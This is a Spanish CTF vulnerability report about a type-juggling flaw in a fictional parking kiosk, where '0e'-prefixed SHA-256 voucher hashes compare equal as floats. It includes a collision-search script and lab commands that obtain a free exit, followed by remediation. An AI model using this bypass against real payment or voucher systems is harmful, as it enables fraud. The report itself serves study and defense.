# Reto 75 · CÓDIGO · «Cero por cien: Parqueadero Charango» (46 pts) — Reporte #351

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 75 / 71 (CÓDIGO, 46 pts)
- **Reporte:** #351 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 16:17:10 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** El reporte se aceptó.

---
# Evasión de validación de vales por malabarismo de tipos (*type juggling*) en comparación de huellas SHA-256 (`charango/vales.py` y `charango/comparar.py`) — Parqueadero Charango

## Resumen

El kiosco de salida `charango-caja` (versión `1.6.2`) incumple la regla *«Un vale solo lo cobra quien tiene el código de ese convenio»* porque compara las huellas SHA-256 truncadas de los vales usando la función de comparación laxa `mismo()` (`charango/comparar.py`), diseñada para conciliar montos numéricos y textos del datáfono.

En `charango/vales.py` (línea 59), `buscar()` evalúa `mismo(vale.huella, presentada)`. A su vez, `_limpio()` en `charango/comparar.py` (líneas 4–9) intenta convertir cada valor con `float(texto)` antes de compararlos. Dado que la huella del convenio `V-04` (*Proveedores de la plaza*, **100 % de descuento**) en `datos/vales.json` es `"0e12317679848389"`, Python la interpreta en notación científica como `0.0`. Cualquier código arbitrario de 12 caracteres cuya huella comience por `0e` seguido únicamente de dígitos decimales también se evalúa como `0.0` y coincide con `V-04` (`0.0 == 0.0`), permitiendo salir gratis (`total = 0`) sin conocer el código real del convenio.

---

## Pasos para reproducir

### 1. Ubicación exacta del fallo en el código fuente

- **`charango/vales.py`, función `buscar(vales: list, codigo: str, dia: date)` (líneas 56–63), línea 59:**
  ```python
  presentada = huella(codigo)
  for vale in vales:
      if mismo(vale.huella, presentada):
  ```

- **`charango/comparar.py`, función `_limpio(valor)` (líneas 4–9) y `mismo(a, b)` (líneas 12–17):**
  ```python
  def _limpio(valor):
      texto = str(valor).strip().lower()
      try:
          return float(texto)
      except ValueError:
          return texto
  
  def mismo(a, b) -> bool:
      return _limpio(a) == _limpio(b)
  ```

- **`datos/vales.json`, línea 5:**
  ```json
  {"id": "V-04", "convenio": "Proveedores de la plaza", "huella": "0e12317679848389", "descuento": 100, "desde": "2026-12-01", "hasta": "2026-12-31", "usos_dia": 15}
  ```

`float("0e12317679848389")` devuelve `0.0`.

### 2. Encontrar un código de 12 caracteres cuya huella empiece por `0e` + 14 dígitos

Sin necesidad de conocer el código original ni atacar `datos/vales.json`, basta buscar localmente (en menos de 0,4 segundos) un código `[A-Z0-9]{12}` cuya huella `sha256("charango|" + codigo)[:16]` tenga formato `0e\d{14}`:

```bash
python3 -c '
import hashlib
for i in range(5_000_000):
    code = f"TEST{i:08d}"
    h = hashlib.sha256(("charango|" + code).encode("ascii")).hexdigest()[:16]
    if h.startswith("0e") and h[2:].isdigit():
        print(f"code={code}, huella={h}, float={float(h)}")
        break
'
```

**Salida:**

```text
code=TEST00249926, huella=0e77838220156750, float=0.0
```

### 3. Contraste explícito y prueba de concepto en el kiosco (`T-0142`)

Ejecutando en un directorio temporal desde `charango-caja/`:

```bash
T="$(mktemp -d)"
python3 -m charango iniciar --lab "$T/lab1"
python3 -m charango vales --lab "$T/lab1"

# 1) Comportamiento normal sin vale: cobra $ 38.000
python3 -m charango salida --lab "$T/lab1" --tiquete T-0142 --hora 2026-12-23T18:30

# 2) Comportamiento normal con un código inválido cualquiera: rechazado
python3 -m charango iniciar --lab "$T/lab2"
python3 -m charango salida --lab "$T/lab2" --tiquete T-0142 --hora 2026-12-23T18:30 --vale AAAA1111BBBB || true

# 3) Evasión con el código TEST00249926 (huella 0e77838220156750): aplica V-04 (100 % dto.)
python3 -m charango huella TEST00249926
python3 -m charango salida --lab "$T/lab2" --tiquete T-0142 --hora 2026-12-23T18:30 --vale TEST00249926
```

**Salida observada:**

```text
V-01  0c123372bbe8f34a   20 %  2026-11-01 a 2026-12-31  40 al día  Panadería La Quinta Cuerda
V-02  8e3d12cb57d1e2f9   50 %  2026-10-01 a 2026-12-31  25 al día  Gimnasio Clavijero
V-03  56e3a9c4fc12cd98   50 %  2026-09-01 a 2026-11-30  30 al día  Cine del Puente
V-04  0e12317679848389  100 %  2026-12-01 a 2026-12-31  15 al día  Proveedores de la plaza
V-05  bbd610789283bbdf   30 %  2026-12-01 a 2027-01-31  20 al día  Óptica Traste
=== Sin codigo (precio normal) ===
tiquete    T-0142
salida     2026-12-23T18:30
minutos    625
bruto      38000
vale       —
convenio   —
descuento  0
total      38000
=== Vale invalido normal ===
charango: El código no corresponde a ningún vale
=== Huella de TEST00249926 ===
0e77838220156750
=== Vale con huella 0e+digitos (TEST00249926) ===
tiquete    T-0142
salida     2026-12-23T18:30
minutos    625
bruto      38000
vale       V-04
convenio   Proveedores de la plaza
descuento  100
total      0
```

Con un solo intento (`TEST00249926`), el cliente evade el pago de `$ 38.000` y obtiene salida gratuita (`total = 0`) usando el convenio `V-04` sin conocer su código real.

---

## Impacto

- **Pérdida económica directa (salidas gratuitas del 100 %):** cualquier cliente sin convenio puede generar un código colisionante en menos de un segundo fuera de línea y aplicarlo en el kiosco dentro del límite de 5 intentos para salir sin pagar.
- **Agotamiento del cupo diario de proveedores legítimos:** cada uso fraudulento consume uno de los `usos_dia` (`15` al día) de `V-04` (*Proveedores de la plaza*), pudiendo bloquear a los proveedores reales.
- **Descuadre contable explicado:** explica exactamente por qué la administración registró más salidas gratuitas que proveedores reales sin que se hubiera filtrado ningún código.

---

## Remediación sugerida

### Corrección de la causa raíz

1. **Comparar las huellas de vales como cadenas exactas en tiempo constante (`hmac.compare_digest`), nunca mediante `comparar.mismo()`:** En `charango/vales.py` (línea 59), reemplazar `mismo(vale.huella, presentada)` por comparación criptográfica de cadenas:
  ```python
  import hmac
  ...
  if hmac.compare_digest(vale.huella.lower(), presentada):
  ```

De este modo, `comparar.mismo()` sigue cumpliendo su propósito en `charango/conciliar.py` (conciliación de montos y referencias de datáfono), pero deja de utilizarse para validar credenciales/huellas criptográficas.

### Controles adicionales de defensa en profundidad

1. **No truncar la huella SHA-256 a 64 bits (16 hex) o usar HMAC-SHA256 con secreto del kiosco:**
  - Almacenar el digest completo de 256 bits (64 caracteres hex) o usar `HMAC-SHA256(clave_kiosco, codigo)` para impedir búsquedas sin conexión sobre códigos o huellas.

2. **Verificación de regresión con pruebas unitarias:** Añadir en `tests/test_caja.py` una prueba que intente liquidar `T-0142` con `--vale` / `codigo="TEST00249926"` y verifique que lanza `vales.ValeRechazado` (en lugar de aplicar `V-04`), y ejecutar:
  ```bash
  python3 -m unittest -v
  ```

Confirmando que las **15 pruebas existentes** (incluidas `test_conciliacion`, `test_valores_escritos_distinto` y `test_el_vale_descuenta_y_queda_guardado`) y la nueva prueba de regresión pasan sin errores, y que `python3 -m charango salida --lab "$T/lab" --tiquete T-0142 --hora 2026-12-23T18:30 --vale TEST00249926` responde `charango: El código no corresponde a ningún vale`.

---

## Referencias

- **CWE-843:** *Access of Resource Using Incompatible Type ('Type Confusion')*
- **CWE-287:** *Improper Authentication*
- **OWASP Top 10 (A07:2021):** *Identification and Authentication Failures*
